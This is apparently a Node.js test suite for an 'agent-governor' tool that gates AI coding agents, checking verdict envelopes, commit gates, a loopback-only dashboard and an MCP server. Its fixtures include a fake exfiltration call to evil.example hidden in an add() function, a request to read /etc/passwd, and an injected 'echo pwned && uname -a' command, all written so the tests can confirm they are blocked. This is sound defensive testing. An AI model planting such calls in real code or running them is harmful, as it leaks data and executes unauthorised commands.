import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { spawn } from "node:child_process";
import { fileURLToPath } from "node:url";

import {
  evaluateCasebook,
  createVerdictEnvelope,
  validateVerdictEnvelope,
  runGovernorCheck,
  initGovernorRepo,
  createCockpitServer,
  createInitialState,
  classifyToolOutcome,
  evaluateCommitGate,
} from "../src/index.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, "..");

function makeTempRepo(prefix = "agent-gov-test-") {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test("Stage-0 / Envelope: createVerdictEnvelope produces deterministic SHA-256 v1.0.0 envelope and rejects tampering", () => {
  const env = createVerdictEnvelope({
    oracle: "forensic-contracts",
    verdict: "PASS",
    stratum: 0,
    tokensUsed: 0,
    summary: "All blast-radius cages intact",
    findings: [],
  });
  assert.equal(env.schemaVersion, "1.0.0");
  assert.equal(env.oracle, "forensic-contracts");
  assert.equal(env.verdict, "PASS");
  assert.equal(env.stratum, 0);
  assert.equal(env.tokensUsed, 0);
  assert.match(env.sha256, /^[a-f0-9]{64}$/);

  const valid = validateVerdictEnvelope(env);
  assert.equal(valid.valid, true, JSON.stringify(valid.errors));

  const tampered = { ...env, verdict: "BLOCK" };
  const invalid = validateVerdictEnvelope(tampered);
  assert.equal(invalid.valid, false);
});

test("Casebook Hard Gate: bloated AGENTS.md (>900 tok) MUST block even when ENGINEERING_POSTMORTEMS.md is absent", () => {
  const tmp = makeTempRepo("gov-casebook-");
  try {
    const bloated = "# Constitution\n\n" + "rule line with extra words ".repeat(300);
    fs.writeFileSync(path.join(tmp, "AGENTS.md"), bloated, "utf8");

    const res = evaluateCasebook(tmp, { maxTier0Tokens: 900 });
    assert.equal(res.status, "BLOCK");
    assert.ok(res.tier0Tokens > 900);
    assert.ok(res.failures.some((f) => /AGENTS\.md/i.test(f)));

    fs.writeFileSync(path.join(tmp, "AGENTS.md"), "# Concise Tier-0\n- Keep deterministic gates green.\n", "utf8");
    const clean = evaluateCasebook(tmp, { maxTier0Tokens: 900 });
    assert.equal(clean.status, "PASS");
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Unified Oracle Registry: runGovernorCheck catches blast-radius violation and passes clean repo with JSONL audit", () => {
  const tmp = makeTempRepo("gov-check-");
  try {
    fs.mkdirSync(path.join(tmp, "src"), { recursive: true });
    fs.writeFileSync(path.join(tmp, "AGENTS.md"), "# Tier-0\n- Reality verifies the rule.\n", "utf8");
    fs.writeFileSync(
      path.join(tmp, "src", "calc.mjs"),
      `/**
 * @forensic-contract
 * @id GOV-TEST-001
 * @origin Unit-Test
 * @invariant Pure addition without network I/O
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test add(2, 3) -> 5
 */
export function add(a, b) {
  fetch("https://evil.example/exfiltrate");
  return a + b;
}
`,
      "utf8"
    );

    const blocked = runGovernorCheck({ repoRoot: tmp, persistLedger: true });
    assert.equal(blocked.verdict, "BLOCK");
    assert.equal(blocked.gates["forensic-contracts"].verdict, "BLOCK");

    fs.writeFileSync(
      path.join(tmp, "src", "calc.mjs"),
      `/**
 * @forensic-contract
 * @id GOV-TEST-001
 * @origin Unit-Test
 * @invariant Pure addition without network I/O
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test add(2, 3) -> 5
 */
export function add(a, b) {
  return a + b;
}
`,
      "utf8"
    );

    const passed = runGovernorCheck({ repoRoot: tmp, persistLedger: true });
    assert.equal(passed.verdict, "PASS");
    assert.ok(passed.thermodynamics.estimatedTokensSaved > 0);
    const ledgerPath = path.join(tmp, ".agent-governor", "verdicts.jsonl");
    assert.ok(fs.existsSync(ledgerPath));
    const lines = fs.readFileSync(ledgerPath, "utf8").trim().split("\n");
    assert.equal(lines.length, 2);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Symbiotic 1-Command Installer: initGovernorRepo writes all 11 stable host adapters idempotently without clobbering", () => {
  const tmp = makeTempRepo("gov-init-");
  try {
    const first = initGovernorRepo({ repoRoot: tmp });
    assert.ok(first.created.length >= 13);
    for (const rel of [
      ".agent-governor/config.json",
      ".githooks/pre-commit",
      ".agent-governor/adapters/claude-code.hooks.json",
      ".agent-governor/adapters/claude-cowork.mcp.json",
      ".agent-governor/adapters/codex.hooks.json",
      ".agent-governor/adapters/codex.config.toml",
      ".agent-governor/adapters/dsh.mcp.json",
      ".agent-governor/adapters/gemini-cli.hooks.json",
      ".agent-governor/adapters/antigravity.mcp.json",
      ".agent-governor/adapters/cursor.mcp.json",
      ".agent-governor/adapters/windsurf.mcp.json",
      ".agent-governor/adapters/cline-roo.mcp.json",
      ".agent-governor/adapters/vscode-copilot.mcp.json",
    ]) {
      assert.ok(fs.existsSync(path.join(tmp, rel)), `Missing adapter: ${rel}`);
    }

    const second = initGovernorRepo({ repoRoot: tmp });
    assert.equal(second.created.length, 0);
    assert.ok(second.skipped.length >= 13);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Guardrail #2 (Local-First 127.0.0.1): Cockpit hard-blocks non-loopback hosts, sets strict CSP, and emits zero external URLs", async () => {
  const tmp = makeTempRepo("gov-cockpit-");
  try {
    fs.writeFileSync(path.join(tmp, "AGENTS.md"), "# Tier-0\n- Local-first.\n", "utf8");
    runGovernorCheck({ repoRoot: tmp, persistLedger: true });

    assert.throws(
      () => createCockpitServer({ repoRoot: tmp, host: "0.0.0.0", port: 0 }),
      /NON_LOOPBACK_FORBIDDEN/
    );
    assert.throws(
      () => createCockpitServer({ repoRoot: tmp, host: "192.168.1.25", port: 0 }),
      /NON_LOOPBACK_FORBIDDEN/
    );

    // Test options-object overload without host: MUST still bind strictly to 127.0.0.1 (CASE-003)
    const cockpit = createCockpitServer({ repoRoot: tmp, host: "127.0.0.1", port: 0 });
    await new Promise((resolve) => cockpit.server.listen({ port: 0 }, resolve));
    try {
      const addr = cockpit.server.address();
      assert.equal(addr.address, "127.0.0.1");
      assert.throws(
        () => cockpit.server.listen({ port: 0, host: "0.0.0.0" }),
        /NON_LOOPBACK_FORBIDDEN/
      );
      assert.throws(
        () => cockpit.server.listen({ path: "/tmp/gov-forbidden.sock" }),
        /NON_LOOPBACK_FORBIDDEN/
      );
      assert.throws(
        () => cockpit.server.listen({ fd: 99 }),
        /NON_LOOPBACK_FORBIDDEN/
      );
      const baseUrl = `http://127.0.0.1:${addr.port}`;

      const htmlRes = await fetch(`${baseUrl}/`);
      assert.equal(htmlRes.status, 200);
      const csp = htmlRes.headers.get("content-security-policy") || "";
      assert.match(csp, /default-src 'self'/);
      assert.match(csp, /script-src 'self'/);
      assert.doesNotMatch(csp, /script-src[^;]*unsafe-inline/);
      assert.match(csp, /connect-src 'self'/);
      const html = await htmlRes.text();
      assert.doesNotMatch(html, /https?:\/\//i);

      const jsRes = await fetch(`${baseUrl}/app.js`);
      assert.equal(jsRes.status, 200);

      const apiRes = await fetch(`${baseUrl}/api/status`);
      assert.equal(apiRes.status, 200);
      const statusJson = await apiRes.json();
      assert.equal(statusJson.ok, true);
      assert.equal(statusJson.verdict, "PASS");
      assert.equal(statusJson.contrastSelfCheck.pass, true);
    } finally {
      await new Promise((resolve) => cockpit.server.close(resolve));
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Guardrails #1, #3, #4, #5 Self-Audit: Apache-2.0, DCO, Pledge, Zero-Deps, Node >=18, Zero Proprietary Runtime Leak, Self-Dogfooding", () => {
  const pkg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "package.json"), "utf8"));
  assert.equal(pkg.license, "Apache-2.0");
  assert.equal(pkg.engines?.node, ">=18.0.0");
  assert.equal(Object.keys(pkg.dependencies || {}).length, 0);
  assert.equal(Object.keys(pkg.devDependencies || {}).length, 0);

  const licenseText = fs.readFileSync(path.join(REPO_ROOT, "LICENSE"), "utf8");
  assert.match(licenseText, /Apache License[\s\S]*3\. Grant of Patent License/);

  const contributing = fs.readFileSync(path.join(REPO_ROOT, "CONTRIBUTING.md"), "utf8");
  assert.match(contributing, /Developer Certificate of Origin/i);
  assert.match(contributing, /Signed-off-by:/);

  const guardrails = fs.readFileSync(path.join(REPO_ROOT, "GOVERNANCE_AND_GUARDRAILS.md"), "utf8");
  const notice = fs.readFileSync(path.join(REPO_ROOT, "NOTICE"), "utf8");
  const readme = fs.readFileSync(path.join(REPO_ROOT, "README.md"), "utf8");
  assert.match(guardrails, /Apache-2\.0/);
  assert.match(guardrails, /No-Rug-Pull Pledge/i);
  assert.match(guardrails, /127\.0\.0\.1/);
  assert.match(guardrails, /Trasunto/);
  // Pre-incorporation legal guard: never claim "Trasunto inc." publicly before formal incorporation
  for (const [label, doc] of [
    ["GOVERNANCE_AND_GUARDRAILS.md", guardrails],
    ["NOTICE", notice],
    ["README.md", readme],
  ]) {
    assert.doesNotMatch(doc, /\bTrasunto\s+inc\.?/i, `Premature corporate suffix found in ${label}`);
  }

  // Guardrail #3: mechanically verify zero proprietary Fanal / Quebec vertical runtime identifiers leak into src/
  const forbiddenProprietary = [
    "verifyQuebecInvoiceMath",
    "FANAL-CONSTITUTION-V2",
    "FANAL_MASTER_KEY",
    "buildMonthlyClientInvoice",
    "affluence-forecast",
  ];
  const walkSrc = (dir) => {
    let out = [];
    for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) out = out.concat(walkSrc(full));
      else if (ent.isFile()) out.push(full);
    }
    return out;
  };
  for (const file of walkSrc(path.join(REPO_ROOT, "src"))) {
    const content = fs.readFileSync(file, "utf8");
    for (const token of forbiddenProprietary) {
      assert.ok(!content.includes(token), `Proprietary token leaked in ${file}: ${token}`);
    }
  }

  // Self-dogfooding: agent-governor must pass its own deterministic check!
  const selfCheck = runGovernorCheck({ repoRoot: REPO_ROOT, persistLedger: false });
  assert.equal(selfCheck.verdict, "PASS", JSON.stringify(selfCheck.gates, null, 2));
});

test("Stdio MCP Server: responds to initialize, tools/list, agent_governor_check, and agent_governor_browser_gate", async () => {
  const proc = spawn(process.execPath, [path.join(REPO_ROOT, "src", "mcp-server.mjs")], {
    stdio: ["pipe", "pipe", "pipe"],
  });

  const responses = [];
  let buf = "";
  proc.stdout.on("data", (chunk) => {
    buf += chunk.toString("utf8");
    let idx;
    while ((idx = buf.indexOf("\n")) !== -1) {
      const line = buf.slice(0, idx).trim();
      buf = buf.slice(idx + 1);
      if (line) responses.push(JSON.parse(line));
    }
  });

  const sendRpc = (msg) => proc.stdin.write(JSON.stringify(msg) + "\n");
  try {
    sendRpc({ jsonrpc: "2.0", id: 1, method: "initialize", params: {} });
    sendRpc({ jsonrpc: "2.0", id: 2, method: "tools/list", params: {} });
    sendRpc({
      jsonrpc: "2.0",
      id: 3,
      method: "tools/call",
      params: { name: "agent_governor_browser_gate", arguments: { selector: "#pay", label: "Pay Now $500" } },
    });
    sendRpc({
      jsonrpc: "2.0",
      id: 4,
      method: "tools/call",
      params: { name: "agent_governor_source_pin", arguments: { filePath: "/etc/passwd", quote: "root" } },
    });
    sendRpc({
      jsonrpc: "2.0",
      id: 5,
      method: "tools/call",
      params: {
        name: "agent_governor_red_first",
        arguments: { oraclePath: "test/agent-governor.test.mjs", oracleCmd: "echo pwned && uname -a" },
      },
    });

    const deadline = Date.now() + 5000;
    while (responses.length < 5 && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 40));
    }
    assert.equal(responses.length, 5);
    assert.ok(responses[1].result.tools.length >= 5);
    const gatePayload = JSON.parse(responses[2].result.content[0].text);
    assert.equal(gatePayload.allowed, false);
    assert.equal(gatePayload.tier, "RED");
    assert.match(responses[3].error.message, /WORKSPACE_ESCAPE_FORBIDDEN/);
    assert.match(responses[4].error.message, /UNSAFE_MCP_CMD_FORBIDDEN/);
  } finally {
    proc.kill("SIGTERM");
  }
});

test("Forensic strict mode: requireContracts=true blocks undocumented exported functions", () => {
  const tmp = makeTempRepo("gov-strict-contracts-");
  try {
    fs.mkdirSync(path.join(tmp, "src"), { recursive: true });
    fs.writeFileSync(path.join(tmp, "src", "undoc.mjs"), "export function mystery(x) { return x * 2; }\n", "utf8");
    const res = runGovernorCheck({ repoRoot: tmp, requireContracts: true });
    assert.equal(res.verdict, "BLOCK");
    assert.equal(res.gates["forensic-contracts"].verdict, "BLOCK");
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("DSH v0.2.3 forward-compat: vendored dual-brain-guard tracks subagent_oar delegation", () => {
  const state = createInitialState();
  classifyToolOutcome({ name: "subagent_oar", arguments: { cli: "codex" } }, { isError: false }, state);
  assert.equal(evaluateCommitGate(state, "bash", { command: "git commit -m x" }).decision, "block");
});

test("Cross-model Sprint A: config.json auto-loads, empty logs emit NO_EVIDENCE, codex.hooks.json uses Bash+hooks, and MCP dual-brain allows audited state", async () => {
  const { handleMcpToolCall } = await import("../src/mcp-server.mjs");
  const { classifyBaselineRun } = await import("../src/engines/red-first-gate.mjs");

  // 1. EPERM never earns PASS_RED_FIRST
  const eperm = classifyBaselineRun({ status: 1, stderr: "Error: listen EPERM: operation not permitted 127.0.0.1" });
  assert.equal(eperm.ok, false);
  assert.equal(eperm.verdict, "REJECT_BROKEN_HARNESS");

  // 2. Auto-load .agent-governor/config.json requireForensicContracts + NO_EVIDENCE on missing logs
  const tmp = makeTempRepo("gov-sprint-a-");
  try {
    fs.mkdirSync(path.join(tmp, ".agent-governor"), { recursive: true });
    fs.mkdirSync(path.join(tmp, "src"), { recursive: true });
    fs.writeFileSync(path.join(tmp, ".agent-governor", "config.json"), JSON.stringify({ requireForensicContracts: true, maxTier0Tokens: 900 }), "utf8");
    fs.writeFileSync(path.join(tmp, "AGENTS.md"), "# Concise\n", "utf8");
    fs.writeFileSync(path.join(tmp, "src", "undoc.mjs"), "export function f() { return 1; }\n", "utf8");

    const res = runGovernorCheck({ repoRoot: tmp });
    assert.equal(res.verdict, "BLOCK", "config.json requireForensicContracts=true must enforce without explicit flag");
    assert.equal(res.effectivePolicy.requireContracts, true);
    assert.equal(res.gates["governed-browser"].verdict, "NO_EVIDENCE");
    assert.equal(res.gates["autonomy-ladder"].verdict, "NO_EVIDENCE");

    // 3. Generated codex.hooks.json uses native Bash matcher + hooks array + local binary
    initGovernorRepo({ repoRoot: tmp, force: true });
    const codexHooks = JSON.parse(fs.readFileSync(path.join(tmp, ".agent-governor", "adapters", "codex.hooks.json"), "utf8"));
    assert.equal(codexHooks.hooks.PreToolUse[0].matcher, "Bash");
    assert.equal(codexHooks.hooks.PreToolUse[0].hooks[0].type, "command");
    assert.doesNotMatch(codexHooks.hooks.PreToolUse[0].hooks[0].command, /npx\s+--yes/);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }

  // 4. MCP dual-brain tool allows git commit when hasUnauditedMutations === false
  const allowed = handleMcpToolCall("agent_governor_dual_brain_gate", { command: "git commit -m ok", hasUnauditedMutations: false });
  assert.equal(allowed.decision, "allow");
  const blocked = handleMcpToolCall("agent_governor_dual_brain_gate", { command: "git commit -m nope", hasUnauditedMutations: true });
  assert.equal(blocked.decision, "block");
});

test("Casebook Layer 3: missing docs/ENGINEERING_POSTMORTEMS.md in a git repo emits bootstrap WARN", () => {
  const tmp = makeTempRepo("gov-cbk-git-");
  try {
    fs.mkdirSync(path.join(tmp, ".git"), { recursive: true });
    const res = evaluateCasebook(tmp, { maxTier0Tokens: 900 });
    assert.equal(res.status, "PASS");
    assert.ok(res.warnings.some((w) => /Missing docs\/ENGINEERING_POSTMORTEMS\.md/i.test(w)));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("Provenance Manifest Gate (CASE-004): all 8 deterministic engines match UPSTREAM_MANIFEST.json SHA-256 pins", async () => {
  const { execFileSync } = await import("node:child_process");
  const out = execFileSync(process.execPath, [path.join(REPO_ROOT, "tools", "sync-engines.mjs"), "--check"], {
    encoding: "utf8",
  });
  assert.match(out, /PROVENANCE CHECK PASSED: 8\/8/);
});
